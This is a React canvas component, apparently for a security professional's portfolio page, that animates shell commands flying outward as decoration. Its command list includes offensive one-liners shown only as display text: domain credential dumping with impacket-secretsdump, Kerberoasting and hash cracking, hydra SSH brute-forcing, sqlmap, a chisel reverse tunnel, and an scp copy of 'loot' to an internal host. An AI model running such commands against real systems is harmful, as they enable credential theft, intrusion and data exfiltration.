import {useEffect, useRef} from 'react';
import {useReducedMotion} from 'motion/react';

const LINUX_COMMANDS = [
  'nmap -sC -sV -p- 10.10.14.0/24',
  'nmap -sU --top-ports 200 172.16.4.0/24',
  'zeek -r capture.pcapng local',
  'impacket-GetUserSPNs corp.local/audit -request',
  'impacket-secretsdump -just-dc corp.local/admin',
  'tshark -i eth0 -Y "kerberos || tls.handshake"',
  'bloodhound-python -d corp.local -c All --zip',
  'ffuf -u https://target.local/FUZZ -w dirs.txt',
  'gobuster dns -d corp.local -w subdomains.txt',
  'ss -tulnp | grep LISTEN',
  'tcpdump -ni any port 443 -w trace.pcap',
  'journalctl -u sshd -f --no-pager',
  'find / -perm -4000 -type f 2>/dev/null',
  'aws sts get-caller-identity',
  'aws iam list-attached-user-policies --user-name ops',
  'az ad signed-in-user show',
  'gcloud projects get-iam-policy prod-sec',
  'curl -sI https://api.target.local/v1/health',
  'hashcat -m 13100 krb5tgs.txt wordlist.txt',
  'john --wordlist=/usr/share/wordlists/rockyou.txt hash',
  'grep -rn "Failed password" /var/log/auth.log',
  'awk \'{print $1}\' access.log | sort | uniq -c',
  'netstat -ano | grep ESTABLISHED',
  'ip route show table all',
  'iptables -L -n -v --line-numbers',
  'nft list ruleset',
  'openssl s_client -connect target.local:443',
  'dig +short TXT _dmarc.target.local',
  'whois -h whois.arin.net 198.51.100.24',
  'nuclei -l live_hosts.txt -severity critical,high',
  'subfinder -d target.local -silent | httpx',
  'sqlmap -u "https://app.local/item?id=4" --batch',
  'hydra -l admin -P pass.txt ssh://10.10.14.22',
  'chisel client 10.10.14.5:8000 R:socks',
  'ssh -D 1080 -N operator@bastion.internal',
  'scp -i id_ed25519 loot.tar.gz ops@10.10.14.5:',
  'chmod 600 ~/.ssh/id_ed25519',
  'systemctl list-units --type=service --state=running',
  'ps auxww | grep -E "nc|socat|python"',
  'lsof -i :4444 -n -P',
  'strace -f -e trace=network ./implant.bin',
  'strings -n 8 payload.elf | head -n 40',
  'objdump -d -M intel binary | grep call',
  'radare2 -AAA ./challenge_bin',
  'yara -r rules/c2_beacons.yar /opt/samples/',
  'suricata -T -c /etc/suricata/suricata.yaml',
  'sigma convert -t splunk rules/kerberoast.yml',
  'jq -r ".events[] | .sourceIPAddress" cloudtrail.json',
  'docker ps --format "table {{.Names}}\\t{{.Ports}}"',
  'kubectl get pods -A -o wide',
  'prowler aws --compliance cis_2.0_aws',
  'scout aws --report-dir ./audit-out',
];

const DARK_PALETTE = [
  '248, 113, 113', // crimson
  '34, 211, 238',  // cyan
  '251, 191, 36',  // amber
  '167, 139, 250', // violet
  '52, 211, 153',  // emerald
  '244, 114, 182', // rose
];

const LIGHT_PALETTE = [
  '220, 38, 38',
  '8, 145, 178',
  '217, 119, 6',
  '124, 58, 237',
  '5, 150, 105',
  '219, 39, 119',
];

interface WarpStar {
  x: number;
  y: number;
  z: number;
  prevZ: number;
  speed: number;
  command: string;
  colorIndex: number;
}

function createShuffledDeck(): string[] {
  const copy = [...LINUX_COMMANDS];
  for (let i = copy.length - 1; i > 0; i--) {
    const j = Math.floor(Math.random() * (i + 1));
    [copy[i], copy[j]] = [copy[j], copy[i]];
  }
  return copy;
}

export function WarpCommandsCanvas() {
  const canvasRef = useRef<HTMLCanvasElement | null>(null);
  const prefersReducedMotion = useReducedMotion();

  useEffect(() => {
    if (prefersReducedMotion) return;
    const canvas = canvasRef.current;
    if (!canvas) return;
    const ctx = canvas.getContext('2d');
    if (!ctx) return;

    let animationId = 0;
    let width = 0;
    let height = 0;
    let dpr = 1;
    let isDark = document.documentElement.classList.contains('dark');

    let deck = createShuffledDeck();
    let deckCursor = 0;
    const nextCommand = () => {
      if (deckCursor >= deck.length) {
        deck = createShuffledDeck();
        deckCursor = 0;
      }
      return deck[deckCursor++];
    };

    const STAR_COUNT = 28;
    const Z_MAX = 1.55;

    const spawnStar = (initialZ?: number): WarpStar => {
      // Radiate evenly around 360 degrees from behind the circular portrait
      const angle = Math.random() * Math.PI * 2;
      const radius = 0.28 + Math.random() * 0.72;
      const z = initialZ ?? Z_MAX * (0.76 + Math.random() * 0.24);
      return {
        x: Math.cos(angle) * radius,
        y: Math.sin(angle) * radius,
        z,
        prevZ: z,
        speed: 0.34 + Math.random() * 0.34,
        command: nextCommand(),
        colorIndex: Math.floor(Math.random() * DARK_PALETTE.length),
      };
    };

    const stars: WarpStar[] = Array.from({length: STAR_COUNT}, (_, i) =>
      spawnStar(0.18 + (i / STAR_COUNT) * (Z_MAX - 0.18)),
    );

    const resize = () => {
      const rect = canvas.getBoundingClientRect();
      width = rect.width;
      height = rect.height;
      dpr = Math.min(window.devicePixelRatio || 1, 2);
      canvas.width = Math.max(1, Math.floor(width * dpr));
      canvas.height = Math.max(1, Math.floor(height * dpr));
      ctx.setTransform(dpr, 0, 0, dpr, 0, 0);
    };

    resize();

    const resizeObserver = new ResizeObserver(resize);
    resizeObserver.observe(canvas);

    const themeObserver = new MutationObserver(() => {
      isDark = document.documentElement.classList.contains('dark');
    });
    themeObserver.observe(document.documentElement, {
      attributes: true,
      attributeFilter: ['class'],
    });

    let lastTime = performance.now();

    const render = (now: number) => {
      const dt = Math.min((now - lastTime) / 1000, 0.05);
      lastTime = now;

      ctx.clearRect(0, 0, width, height);

      const cx = width * 0.5;
      const cy = height * 0.5;
      const fov = Math.min(width, height) * 0.54;
      const palette = isDark ? DARK_PALETTE : LIGHT_PALETTE;

      ctx.textAlign = 'center';
      ctx.textBaseline = 'middle';

      for (let i = 0; i < stars.length; i++) {
        const star = stars[i];
        star.prevZ = star.z;
        star.z -= star.speed * dt;

        const sx = cx + (star.x / star.z) * fov;
        const sy = cy + (star.y / star.z) * fov;
        const prevSx = cx + (star.x / star.prevZ) * fov;
        const prevSy = cy + (star.y / star.prevZ) * fov;

        // Respawn once it rushes past the scan field bounds
        if (
          star.z <= 0.1 ||
          sx < -160 ||
          sx > width + 160 ||
          sy < -60 ||
          sy > height + 60
        ) {
          stars[i] = spawnStar();
          continue;
        }

        // Depth progression: 0 (far) -> 1 (right in front of viewer)
        const progress = 1 - star.z / Z_MAX;

        // Smooth fade-in from behind portrait, peak mid-warp, fade-out near edge
        let alpha = 0;
        if (progress < 0.26) {
          alpha = progress / 0.26;
        } else if (progress > 0.74) {
          alpha = Math.max(0, (1 - progress) / 0.26);
        } else {
          alpha = 1;
        }

        const maxOpacity = isDark ? 0.72 : 0.52;
        const finalAlpha = alpha * maxOpacity;
        if (finalAlpha <= 0.01) continue;

        const fontSize = Math.max(6.5, Math.min(13.5, 6 + progress * 7.8));
        const rgb = palette[star.colorIndex];

        // Subtle high-speed warp trail streak behind the command
        const trailX = sx - (sx - prevSx) * 7;
        const trailY = sy - (sy - prevSy) * 7;
        ctx.beginPath();
        ctx.moveTo(trailX, trailY);
        ctx.lineTo(sx, sy);
        ctx.strokeStyle = `rgba(${rgb}, ${(finalAlpha * 0.42).toFixed(3)})`;
        ctx.lineWidth = Math.max(0.75, progress * 1.5);
        ctx.stroke();

        // Crisp monospace Linux command text rushing outward
        ctx.font = `500 ${fontSize.toFixed(1)}px "JetBrains Mono", ui-monospace, monospace`;
        if (isDark) {
          ctx.shadowColor = `rgba(${rgb}, 0.6)`;
          ctx.shadowBlur = 8 * progress + 3;
        } else {
          ctx.shadowBlur = 0;
        }
        ctx.fillStyle = `rgba(${rgb}, ${finalAlpha.toFixed(3)})`;
        ctx.fillText(`$ ${star.command}`, sx, sy);
        ctx.shadowBlur = 0;
      }

      animationId = window.requestAnimationFrame(render);
    };

    animationId = window.requestAnimationFrame(render);

    return () => {
      window.cancelAnimationFrame(animationId);
      resizeObserver.disconnect();
      themeObserver.disconnect();
    };
  }, [prefersReducedMotion]);

  if (prefersReducedMotion) return null;

  return (
    <div
      aria-hidden="true"
      className="pointer-events-none select-none absolute inset-0 z-0 overflow-hidden"
    >
      <canvas ref={canvasRef} className="h-full w-full" />
    </div>
  );
}
